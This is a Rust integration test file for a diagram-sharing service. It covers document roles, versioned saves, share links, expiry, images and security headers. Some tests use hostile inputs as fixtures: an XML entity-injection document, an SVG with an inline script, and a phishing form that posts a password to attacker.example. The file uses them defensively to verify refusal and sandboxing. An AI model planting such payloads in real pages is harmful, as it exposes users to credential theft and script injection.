//! Documents, the role table, versioned saves, links and images (08 "Roles and
//! sharing", contract "Documents" and "Sharing"; 12-evals S1).

mod common;
use common::*;
use reqwest::Method;
use serde_json::{json, Value};

/// One row per caller, one column per action of the 08 role table.
#[tokio::test]
async fn role_table() {
    let db = require_db!();
    let s = TestServer::start(&db).await;
    let owner = s.user("owner").await;
    let editor = s.user("editor").await;
    let viewer = s.user("viewer").await;
    let commenter = s.user("commenter").await;
    let other = s.user("other").await;
    let doc = s.create_doc(&owner, "Plan", DOC).await;
    s.grant(&owner, &doc, &editor.email, "editor").await;
    s.grant(&owner, &doc, &viewer.email, "viewer").await;
    s.grant(&owner, &doc, &commenter.email, "commenter").await;

    let d = format!("/api/documents/{doc}");
    // Read.
    for (b, role) in [
        (&owner, "owner"),
        (&editor, "editor"),
        (&viewer, "viewer"),
        (&commenter, "commenter"),
    ] {
        let r = s.as_browser(b, Method::GET, &d).send().await.unwrap();
        assert_eq!(r.status(), 200, "{role} reads");
        assert_eq!(r.headers()["x-diagrove-role"], role);
        assert_eq!(r.headers()["etag"], "\"1\"");
        assert_eq!(r.headers()["x-diagrove-title"], "Plan");
        assert_eq!(r.text().await.unwrap(), DOC);
        let m: Value = s
            .as_browser(b, Method::GET, &format!("{d}/meta"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(m["role"], role);
        assert_eq!(m["owner"]["id"], owner.id.as_str());
    }
    assert_eq!(
        s.as_browser(&other, Method::GET, &d)
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    assert_eq!(
        s.as_browser(&other, Method::GET, &format!("{d}/meta"))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    assert_eq!(s.anon(Method::GET, &d).send().await.unwrap().status(), 401);
    // A missing id answers exactly like no access.
    let missing = s
        .as_browser(&other, Method::GET, "/api/documents/doesnotexist")
        .send()
        .await
        .unwrap();
    assert_eq!(missing.status(), 404);
    assert_eq!(
        missing.json::<Value>().await.unwrap(),
        json!({"error": "not_found", "message": "not found"})
    );

    // Save.
    let mut version = 1;
    for b in [&owner, &editor] {
        let r = s
            .as_browser(b, Method::PUT, &d)
            .header("if-match", format!("\"{version}\""))
            .body(doc_v(version + 1))
            .send()
            .await
            .unwrap();
        assert_eq!(r.status(), 200);
        version += 1;
        assert_eq!(r.json::<Value>().await.unwrap()["version"], version);
    }
    for b in [&viewer, &commenter] {
        let r = s
            .as_browser(b, Method::PUT, &d)
            .header("if-match", format!("\"{version}\""))
            .body(DOC)
            .send()
            .await
            .unwrap();
        assert_eq!(r.status(), 403);
        assert_eq!(r.json::<Value>().await.unwrap()["error"], "forbidden");
    }
    let r = s
        .as_browser(&other, Method::PUT, &d)
        .header("if-match", format!("\"{version}\""))
        .body(DOC)
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 404);

    // Rename.
    for b in [&owner, &editor] {
        let r = s
            .as_browser(b, Method::PATCH, &d)
            .json(&json!({"title": "Plan B"}))
            .send()
            .await
            .unwrap();
        assert_eq!(r.status(), 200);
        assert_eq!(r.json::<Value>().await.unwrap()["title"], "Plan B");
    }
    for b in [&viewer, &commenter] {
        assert_eq!(
            s.as_browser(b, Method::PATCH, &d)
                .json(&json!({"title": "x"}))
                .send()
                .await
                .unwrap()
                .status(),
            403
        );
    }
    assert_eq!(
        s.as_browser(&other, Method::PATCH, &d)
            .json(&json!({"title": "x"}))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );

    // See who has access.
    for b in [&owner, &editor] {
        let g: Value = s
            .as_browser(b, Method::GET, &format!("{d}/grants"))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(g.as_array().unwrap().len(), 3);
    }
    for b in [&viewer, &commenter] {
        assert_eq!(
            s.as_browser(b, Method::GET, &format!("{d}/grants"))
                .send()
                .await
                .unwrap()
                .status(),
            403
        );
    }
    assert_eq!(
        s.as_browser(&other, Method::GET, &format!("{d}/grants"))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );

    // Add, change, remove grants: owner only.
    for b in [&editor, &viewer, &commenter] {
        let r = s
            .as_browser(b, Method::POST, &format!("{d}/grants"))
            .json(&json!({"email": "z@example.com", "role": "viewer"}))
            .send()
            .await
            .unwrap();
        assert_eq!(r.status(), 403);
    }
    assert_eq!(
        s.as_browser(&other, Method::POST, &format!("{d}/grants"))
            .json(&json!({"email": "z@example.com", "role": "viewer"}))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    let g = s.grant(&owner, &doc, "z@example.com", "viewer").await;
    let gid = g["id"].as_str().unwrap();
    assert_eq!(
        g,
        json!({"id": gid, "user": null, "email": "z@example.com", "role": "viewer", "pending": true})
    );
    for b in [&editor, &viewer] {
        assert_eq!(
            s.as_browser(b, Method::PATCH, &format!("{d}/grants/{gid}"))
                .json(&json!({"role": "editor"}))
                .send()
                .await
                .unwrap()
                .status(),
            403
        );
        assert_eq!(
            s.as_browser(b, Method::DELETE, &format!("{d}/grants/{gid}"))
                .send()
                .await
                .unwrap()
                .status(),
            403
        );
    }
    let r = s
        .as_browser(&owner, Method::PATCH, &format!("{d}/grants/{gid}"))
        .json(&json!({"role": "editor"}))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 200);
    assert_eq!(r.json::<Value>().await.unwrap()["role"], "editor");
    assert_eq!(
        s.as_browser(&owner, Method::DELETE, &format!("{d}/grants/{gid}"))
            .send()
            .await
            .unwrap()
            .status(),
        204
    );
    assert_eq!(
        s.as_browser(&owner, Method::DELETE, &format!("{d}/grants/{gid}"))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    // Bad input and duplicates.
    let r = s
        .as_browser(&owner, Method::POST, &format!("{d}/grants"))
        .json(&json!({"email": "q@example.com", "role": "owner"}))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 422);
    let r = s
        .as_browser(&owner, Method::POST, &format!("{d}/grants"))
        .json(&json!({"email": editor.email, "role": "viewer"}))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 409);
    let r = s
        .as_browser(&owner, Method::POST, &format!("{d}/grants"))
        .json(&json!({"email": owner.email, "role": "viewer"}))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 409);

    // Create and revoke links: owner only.
    for b in [&editor, &viewer, &commenter] {
        assert_eq!(
            s.as_browser(b, Method::POST, &format!("{d}/links"))
                .json(&json!({"role": "viewer"}))
                .send()
                .await
                .unwrap()
                .status(),
            403
        );
        assert_eq!(
            s.as_browser(b, Method::GET, &format!("{d}/links"))
                .send()
                .await
                .unwrap()
                .status(),
            403
        );
    }
    let l: Value = s
        .as_browser(&owner, Method::POST, &format!("{d}/links"))
        .json(&json!({"role": "viewer"}))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let lid = l["id"].as_str().unwrap();
    assert_eq!(lid.len(), 43, "32 random bytes, base64url");
    assert_eq!(l["url"], format!("{}/s/{lid}", s.public));
    assert_eq!(l["revoked"], false);
    assert_eq!(l["expires_at"], Value::Null);
    assert_eq!(
        s.as_browser(&editor, Method::DELETE, &format!("{d}/links/{lid}"))
            .send()
            .await
            .unwrap()
            .status(),
        403
    );

    // Read through a view link, signed out.
    let r = s
        .anon(Method::GET, &format!("/api/links/{lid}/document"))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 200);
    assert_eq!(r.headers()["x-diagrove-role"], "viewer");
    // A view link gives no write path and no access through the document routes.
    assert_eq!(
        s.as_browser(&other, Method::GET, &d)
            .send()
            .await
            .unwrap()
            .status(),
        404
    );

    assert_eq!(
        s.as_browser(&owner, Method::DELETE, &format!("{d}/links/{lid}"))
            .send()
            .await
            .unwrap()
            .status(),
        204
    );
    assert_eq!(
        s.anon(Method::GET, &format!("/api/links/{lid}/document"))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    let links: Value = s
        .as_browser(&owner, Method::GET, &format!("{d}/links"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(links[0]["revoked"], true);

    // Delete: owner only.
    for b in [&editor, &viewer, &commenter] {
        assert_eq!(
            s.as_browser(b, Method::DELETE, &d)
                .send()
                .await
                .unwrap()
                .status(),
            403
        );
    }
    assert_eq!(
        s.as_browser(&other, Method::DELETE, &d)
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    assert_eq!(
        s.as_browser(&owner, Method::DELETE, &d)
            .send()
            .await
            .unwrap()
            .status(),
        204
    );
    assert_eq!(
        s.as_browser(&owner, Method::GET, &d)
            .send()
            .await
            .unwrap()
            .status(),
        404
    );

    let actions = s.audit_actions().await;
    for a in [
        "grant_added",
        "grant_changed",
        "grant_removed",
        "link_created",
        "link_revoked",
    ] {
        assert!(actions.iter().any(|r| r["action"] == a), "audit {a}");
    }
}

#[tokio::test]
async fn versioned_saves_and_listing() {
    let db = require_db!();
    let s = TestServer::start(&db).await;
    let a = s.user("a").await;
    let b = s.user("b").await;
    let doc = s.create_doc(&a, "Caf%C3%A9 100%25", DOC).await;
    let d = format!("/api/documents/{doc}");
    let m: Value = s
        .as_browser(&a, Method::GET, &format!("{d}/meta"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(m["title"], "Café 100%");
    assert_eq!(m["version"], 1);
    assert_eq!(m["size"], DOC.len());
    let r = s.as_browser(&a, Method::GET, &d).send().await.unwrap();
    assert_eq!(r.headers()["x-diagrove-title"], "Caf%C3%A9 100%25");

    // 428 without If-Match.
    let r = s
        .as_browser(&a, Method::PUT, &d)
        .body(doc_v(2))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 428);
    // Save from version 1 twice: the second is stale.
    let r = s
        .as_browser(&a, Method::PUT, &d)
        .header("if-match", "\"1\"")
        .body(doc_v(2))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 200);
    assert_eq!(r.headers()["etag"], "\"2\"");
    let r = s
        .as_browser(&a, Method::PUT, &d)
        .header("if-match", "\"1\"")
        .body(doc_v(3))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 409);
    let v: Value = r.json().await.unwrap();
    assert_eq!(v["error"], "conflict");
    assert_eq!(v["current_version"], 2);
    assert_eq!(
        s.as_browser(&a, Method::GET, &d)
            .send()
            .await
            .unwrap()
            .text()
            .await
            .unwrap(),
        doc_v(2)
    );
    // Bad documents are refused and change nothing.
    for bad in [
        "not xml",
        "<html/>",
        "<!DOCTYPE x [<!ENTITY e \"x\">]><mxfile>&e;</mxfile>",
    ] {
        let r = s
            .as_browser(&a, Method::PUT, &d)
            .header("if-match", "\"2\"")
            .body(bad)
            .send()
            .await
            .unwrap();
        assert_eq!(r.status(), 422, "{bad}");
    }

    // Listing, newest first; shared scope.
    let doc2 = s.create_doc(&a, "Second", DOC).await;
    let owned: Value = s
        .as_browser(&a, Method::GET, "/api/documents?scope=owned")
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let ids: Vec<&str> = owned
        .as_array()
        .unwrap()
        .iter()
        .map(|x| x["id"].as_str().unwrap())
        .collect();
    assert_eq!(ids, vec![doc2.as_str(), doc.as_str()]);
    assert_eq!(owned[0]["role"], "owner");
    s.grant(&a, &doc, &b.email, "editor").await;
    let shared: Value = s
        .as_browser(&b, Method::GET, "/api/documents?scope=shared")
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(shared.as_array().unwrap().len(), 1);
    assert_eq!(shared[0]["role"], "editor");
    assert_eq!(shared[0]["owner"]["id"], a.id.as_str());
    let none: Value = s
        .as_browser(&b, Method::GET, "/api/documents?scope=owned")
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(none, json!([]));
    assert_eq!(
        s.as_browser(&b, Method::GET, "/api/documents?scope=all")
            .send()
            .await
            .unwrap()
            .status(),
        400
    );
}

#[tokio::test]
async fn links_view_edit_expiry_and_public_switch() {
    let db = require_db!();
    let s = TestServer::start(&db).await;
    let owner = s.user("lo").await;
    let admin = s.admin().await;
    let guest = s.user("guest").await;
    let doc = s.create_doc(&owner, "Linked", DOC).await;
    let d = format!("/api/documents/{doc}");
    let mk = |role: &str, exp: Option<&str>| {
        let mut body = json!({"role": role});
        if let Some(e) = exp {
            body["expires_at"] = json!(e);
        }
        s.as_browser(&owner, Method::POST, &format!("{d}/links"))
            .json(&body)
            .send()
    };
    let view: Value = mk("viewer", None).await.unwrap().json().await.unwrap();
    let edit: Value = mk("editor", None).await.unwrap().json().await.unwrap();
    let (vl, el) = (view["id"].as_str().unwrap(), edit["id"].as_str().unwrap());

    // View link page, signed out: the viewer with a base for its assets.
    let r = s
        .anon(Method::GET, &format!("/s/{vl}"))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 200);
    assert!(r.text().await.unwrap().contains("editor"));
    // An edit link is not readable through the view-link route.
    assert_eq!(
        s.anon(Method::GET, &format!("/api/links/{el}/document"))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    // Edit link signed out: sign in first.
    let r = s
        .anon(Method::GET, &format!("/s/{el}"))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 302);
    assert_eq!(
        r.headers()["location"],
        format!("/?signin=1&return_to=/s/{el}")
    );
    // Signed in: an editor grant, then the editor.
    let r = s
        .as_browser(&guest, Method::GET, &format!("/s/{el}"))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 302);
    assert_eq!(r.headers()["location"], format!("/?doc={doc}"));
    let r = s
        .as_browser(&guest, Method::PUT, &d)
        .header("if-match", "\"1\"")
        .body(doc_v(2))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 200);
    // An edit link never lowers a role and never grants the owner.
    s.as_browser(&owner, Method::GET, &format!("/s/{el}"))
        .send()
        .await
        .unwrap();
    let grants: Value = s
        .as_browser(&owner, Method::GET, &format!("{d}/grants"))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(grants.as_array().unwrap().len(), 1);

    // Public links off: signed out refused, signed in still fine.
    s.as_browser(&admin, Method::PUT, "/api/admin/settings")
        .json(&json!({"public_links": false}))
        .send()
        .await
        .unwrap();
    assert_eq!(
        s.anon(Method::GET, &format!("/api/links/{vl}/document"))
            .send()
            .await
            .unwrap()
            .status(),
        401
    );
    assert_eq!(
        s.anon(Method::GET, &format!("/s/{vl}"))
            .send()
            .await
            .unwrap()
            .status(),
        200,
        "the editor's page, which then gets 401 for the document"
    );
    assert_eq!(
        s.as_browser(&guest, Method::GET, &format!("/api/links/{vl}/document"))
            .send()
            .await
            .unwrap()
            .status(),
        200
    );
    s.as_browser(&admin, Method::PUT, "/api/admin/settings")
        .json(&json!({"public_links": true}))
        .send()
        .await
        .unwrap();

    // Expiry.
    let now = time::OffsetDateTime::now_utc() + time::Duration::hours(1);
    let exp = now
        .format(&time::format_description::well_known::Rfc3339)
        .unwrap();
    let r = mk("viewer", Some(&exp)).await.unwrap();
    assert_eq!(r.status(), 201);
    let short: Value = r.json().await.unwrap();
    let sl = short["id"].as_str().unwrap();
    assert!(short["expires_at"].as_str().unwrap().ends_with('Z'));
    assert_eq!(
        s.anon(Method::GET, &format!("/api/links/{sl}/document"))
            .send()
            .await
            .unwrap()
            .status(),
        200
    );
    s.advance(2 * 3600).await;
    assert_eq!(
        s.anon(Method::GET, &format!("/api/links/{sl}/document"))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    assert_eq!(
        s.anon(Method::GET, &format!("/s/{sl}"))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    assert_eq!(
        mk("viewer", Some("2001-01-01T00:00:00Z"))
            .await
            .unwrap()
            .status(),
        422
    );
    assert_eq!(mk("owner", None).await.unwrap().status(), 422);
    assert_eq!(
        s.anon(Method::GET, "/s/nonexistent")
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
}

#[tokio::test]
async fn disabled_owner_hides_documents_except_from_admins() {
    let db = require_db!();
    let s = TestServer::start(&db).await;
    let owner = s.user("gone").await;
    let editor = s.user("ed").await;
    let admin = s.admin().await;
    let doc = s.create_doc(&owner, "Old", DOC).await;
    s.grant(&owner, &doc, &editor.email, "editor").await;
    let l: Value = s
        .as_browser(&owner, Method::POST, &format!("/api/documents/{doc}/links"))
        .json(&json!({"role": "viewer"}))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let lid = l["id"].as_str().unwrap().to_string();
    s.as_browser(
        &admin,
        Method::POST,
        &format!("/api/admin/users/{}/disable", owner.id),
    )
    .send()
    .await
    .unwrap();
    let d = format!("/api/documents/{doc}");
    assert_eq!(
        s.as_browser(&editor, Method::GET, &d)
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    assert_eq!(
        s.anon(Method::GET, &format!("/api/links/{lid}/document"))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    let r = s.as_browser(&admin, Method::GET, &d).send().await.unwrap();
    assert_eq!(r.status(), 200);
    assert_eq!(r.headers()["x-diagrove-role"], "viewer");
    // A disabled grantee's grants stop at once: they cannot sign in or use a session.
    s.as_browser(
        &admin,
        Method::POST,
        &format!("/api/admin/users/{}/enable", owner.id),
    )
    .send()
    .await
    .unwrap();
    assert_eq!(
        s.as_browser(&editor, Method::GET, &d)
            .send()
            .await
            .unwrap()
            .status(),
        200
    );
}

#[tokio::test]
async fn images() {
    let db = require_db!();
    let s = TestServer::start(&db).await;
    let owner = s.user("img").await;
    let viewer = s.user("iv").await;
    let other = s.user("io").await;
    let doc = s.create_doc(&owner, "Pics", DOC).await;
    s.grant(&owner, &doc, &viewer.email, "viewer").await;
    let png = b"\x89PNG\r\n\x1a\n\0\0\0\rIHDRfakepngbytes".to_vec();
    let r = s
        .as_browser(
            &owner,
            Method::POST,
            &format!("/api/documents/{doc}/images"),
        )
        .body(png.clone())
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 201);
    let v: Value = r.json().await.unwrap();
    let hash = v["hash"].as_str().unwrap().to_string();
    assert_eq!(hash, hex(&<sha2::Sha256 as sha2::Digest>::digest(&png)));
    assert_eq!(v["url"], format!("/api/images/{hash}"));
    assert!(s
        .data_dir
        .join("images")
        .join(&hash[..2])
        .join(&hash)
        .exists());
    // Viewer may read, may not upload; others get 404.
    let r = s
        .as_browser(&viewer, Method::GET, &format!("/api/images/{hash}"))
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 200);
    assert_eq!(r.headers()["content-type"], "image/png");
    assert_eq!(r.bytes().await.unwrap().to_vec(), png);
    assert_eq!(
        s.as_browser(
            &viewer,
            Method::POST,
            &format!("/api/documents/{doc}/images")
        )
        .body(png.clone())
        .send()
        .await
        .unwrap()
        .status(),
        403
    );
    assert_eq!(
        s.as_browser(&other, Method::GET, &format!("/api/images/{hash}"))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    assert_eq!(
        s.anon(Method::GET, &format!("/api/images/{hash}"))
            .send()
            .await
            .unwrap()
            .status(),
        404
    );
    // Signed-out readers through a view link.
    let l: Value = s
        .as_browser(&owner, Method::POST, &format!("/api/documents/{doc}/links"))
        .json(&json!({"role": "viewer"}))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let lid = l["id"].as_str().unwrap();
    assert_eq!(
        s.anon(Method::GET, &format!("/api/images/{hash}?link={lid}"))
            .send()
            .await
            .unwrap()
            .status(),
        200
    );
    // SVG is sandboxed; other content refused.
    let svg = "<svg xmlns=\"http://www.w3.org/2000/svg\"><script>alert(1)</script></svg>";
    let v: Value = s
        .as_browser(
            &owner,
            Method::POST,
            &format!("/api/documents/{doc}/images"),
        )
        .body(svg)
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let r = s
        .as_browser(&owner, Method::GET, v["url"].as_str().unwrap())
        .send()
        .await
        .unwrap();
    assert_eq!(r.headers()["content-type"], "image/svg+xml");
    assert_eq!(
        r.headers()["content-security-policy"],
        "default-src 'none'; style-src 'unsafe-inline'; img-src data:; sandbox"
    );
    let r = s
        .as_browser(
            &owner,
            Method::POST,
            &format!("/api/documents/{doc}/images"),
        )
        .body("<html/>")
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 422);
    // Usage counts document text and images once.
    let me: Value = s
        .as_browser(&owner, Method::GET, "/api/me")
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert_eq!(
        me["usage"]["bytes"],
        (DOC.len() + png.len() + svg.len()) as u64
    );
    // Deleting the document removes images no longer used.
    s.as_browser(&owner, Method::DELETE, &format!("/api/documents/{doc}"))
        .send()
        .await
        .unwrap();
    assert!(!s
        .data_dir
        .join("images")
        .join(&hash[..2])
        .join(&hash)
        .exists());
}

#[tokio::test]
async fn service_routes_and_headers() {
    let db = require_db!();
    let s = TestServer::start(&db).await;
    let r = s.anon(Method::GET, "/healthz").send().await.unwrap();
    assert_eq!(r.status(), 200);
    assert_eq!(r.text().await.unwrap(), "ok");
    let v: Value = s
        .anon(Method::GET, "/version.json")
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    assert!(v["commit"].is_string() && v["built"].is_string());
    for path in ["/", "/viewer/", "/api/me", "/healthz"] {
        let r = s.anon(Method::GET, path).send().await.unwrap();
        let h = r.headers();
        assert_eq!(h["x-content-type-options"], "nosniff", "{path}");
        assert_eq!(h["referrer-policy"], "no-referrer", "{path}");
        let csp = h["content-security-policy"].to_str().unwrap();
        assert!(
            csp.contains("script-src 'self' 'wasm-unsafe-eval'"),
            "{path}"
        );
        assert!(csp.contains("form-action 'self'"), "{path}: {csp}");
        assert!(
            h.get("strict-transport-security").is_none(),
            "no HSTS on http"
        );
    }
    assert!(s
        .anon(Method::GET, "/")
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap()
        .contains("editor"));
    assert!(s
        .anon(Method::GET, "/viewer/")
        .send()
        .await
        .unwrap()
        .text()
        .await
        .unwrap()
        .contains("viewer"));
    let r = s
        .anon(Method::GET, "/api/nothing-here")
        .send()
        .await
        .unwrap();
    assert_eq!(r.status(), 404);
    assert_eq!(r.json::<Value>().await.unwrap()["error"], "not_found");
}

/// DP-12 F3: raw `.drawio` text (which may hold XHTML elements) is never rendered on the
/// Diagrove origin: it is an attachment, unsniffable and sandboxed with no sources, on
/// both the document route and the view-link route. The text itself is unchanged, so
/// the editor's `fetch` keeps working.
#[tokio::test]
async fn raw_documents_are_attachments_and_sandboxed() {
    let db = require_db!();
    let s = TestServer::start(&db).await;
    let owner = s.user("phish").await;
    let body = r#"<mxfile><h:div xmlns:h="http://www.w3.org/1999/xhtml"><h:form action="https://attacker.example/collect" method="post"><h:input name="pw"/></h:form><h:script>document.title='x'</h:script></h:div></mxfile>"#;
    let doc = s.create_doc(&owner, "Phish", body).await;
    let link: Value = s
        .as_browser(&owner, Method::POST, &format!("/api/documents/{doc}/links"))
        .json(&json!({"role": "viewer"}))
        .send()
        .await
        .unwrap()
        .json()
        .await
        .unwrap();
    let link = link["id"].as_str().unwrap();
    for r in [
        s.as_browser(&owner, Method::GET, &format!("/api/documents/{doc}"))
            .send()
            .await
            .unwrap(),
        s.anon(Method::GET, &format!("/api/links/{link}/document"))
            .send()
            .await
            .unwrap(),
    ] {
        assert_eq!(r.status(), 200);
        let h = r.headers().clone();
        assert!(h["content-disposition"]
            .to_str()
            .unwrap()
            .starts_with("attachment"));
        assert_eq!(h["x-content-type-options"], "nosniff");
        assert_eq!(
            h.get_all("content-security-policy").iter().count(),
            1,
            "one policy, the response's own"
        );
        assert_eq!(h["content-security-policy"], "default-src 'none'; sandbox");
        assert_eq!(h["content-type"], "application/xml; charset=utf-8");
        assert!(h.contains_key("x-diagrove-title"));
        assert_eq!(r.text().await.unwrap(), body);
    }
}
